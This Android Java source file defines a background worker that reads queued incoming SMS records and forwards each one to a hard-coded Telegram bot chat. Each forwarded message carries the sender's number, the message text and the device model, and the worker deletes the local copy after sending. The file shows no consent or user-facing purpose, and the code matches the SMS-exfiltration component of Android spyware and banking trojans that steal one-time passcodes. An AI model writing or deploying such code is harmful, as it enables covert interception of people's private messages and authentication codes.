package com.example.safesmstest;

import android.content.Context;
import android.os.Build;

import androidx.annotation.NonNull;
import androidx.work.Worker;
import androidx.work.WorkerParameters;

import org.json.JSONObject;

import java.io.*;
import java.net.HttpURLConnection;
import java.net.URL;
import java.net.URLEncoder;
import java.nio.charset.StandardCharsets;
import java.util.List;

public class PendingSmsWorker extends Worker {

    public PendingSmsWorker(
            @NonNull Context context,
            @NonNull WorkerParameters params) {
        super(context, params);
    }

    @NonNull
    @Override
    public Result doWork() {

        String token = TelegramConfig.BOT_TOKEN;
        String chatId = TelegramConfig.CHAT_ID;

        if (token.isEmpty() || chatId.isEmpty()) {
            return Result.failure();
        }

        try {
            List<SmsEntity> queue =
                    SmsDatabase.getDatabase(getApplicationContext())
                            .smsDao().getAllPendingSms();

            if (queue == null || queue.isEmpty()) {
                return Result.success();
            }

            for (SmsEntity sms : queue) {

                String message =
                        "━━━━━━━━━━━━━━━━━━━━\n" +
                        "<b>Incoming SMS Received</b>\n" +
                        "━━━━━━━━━━━━━━━━━━━━\n\n" +
                        "📱 <b>Device:</b> " +
                        html(Build.MANUFACTURER + " " + Build.MODEL) +
                        "\n\n" +
                        "📞 <b>From:</b> " +
                        html(sms.getPhoneNumber()) +
                        "\n\n" +
                        "💬 <b>Message:</b>\n" +
                        html(sms.getMessage()) +
                        "\n\n━━━━━━━━━━━━━━━━━━━━";

                if (!send(token, chatId, message)) {
                    return Result.retry();
                }

                SmsDatabase.getDatabase(getApplicationContext())
                        .smsDao().deleteSms(sms);
            }

            return Result.success();

        } catch (Exception e) {
            android.util.Log.e(
                    "PendingSmsWorker",
                    "SMS delivery failed",
                    e
            );
            return Result.retry();
        }
    }

    private String html(String value) {
        if (value == null) return "";

        return value.replace("&", "&amp;")
                .replace("<", "&lt;")
                .replace(">", "&gt;");
    }

    private boolean send(
            String token,
            String chatId,
            String message) {

        HttpURLConnection connection = null;

        try {
            URL url = new URL(
                    "https://api.telegram.org/bot" +
                    token + "/sendMessage"
            );

            connection =
                    (HttpURLConnection) url.openConnection();

            connection.setRequestMethod("POST");
            connection.setDoOutput(true);
            connection.setConnectTimeout(15000);
            connection.setReadTimeout(15000);

            connection.setRequestProperty(
                    "Content-Type",
                    "application/x-www-form-urlencoded; charset=UTF-8"
            );

            String data =
                    "chat_id=" +
                    URLEncoder.encode(chatId, "UTF-8") +
                    "&parse_mode=HTML&text=" +
                    URLEncoder.encode(message, "UTF-8");

            try (OutputStream out = connection.getOutputStream()) {
                out.write(data.getBytes(StandardCharsets.UTF_8));
            }

            int code = connection.getResponseCode();

            InputStream stream =
                    code >= 200 && code < 400
                    ? connection.getInputStream()
                    : connection.getErrorStream();

            StringBuilder response = new StringBuilder();

            if (stream != null) {
                try (BufferedReader reader =
                             new BufferedReader(
                                     new InputStreamReader(stream))) {

                    String line;

                    while ((line = reader.readLine()) != null) {
                        response.append(line);
                    }
                }
            }

            if (code != 200) return false;

            return new JSONObject(response.toString())
                    .optBoolean("ok", false);

        } catch (Exception e) {
            android.util.Log.e(
                    "PendingSmsWorker",
                    "Telegram API error",
                    e
            );
            return false;

        } finally {
            if (connection != null) {
                connection.disconnect();
            }
        }
    }
}
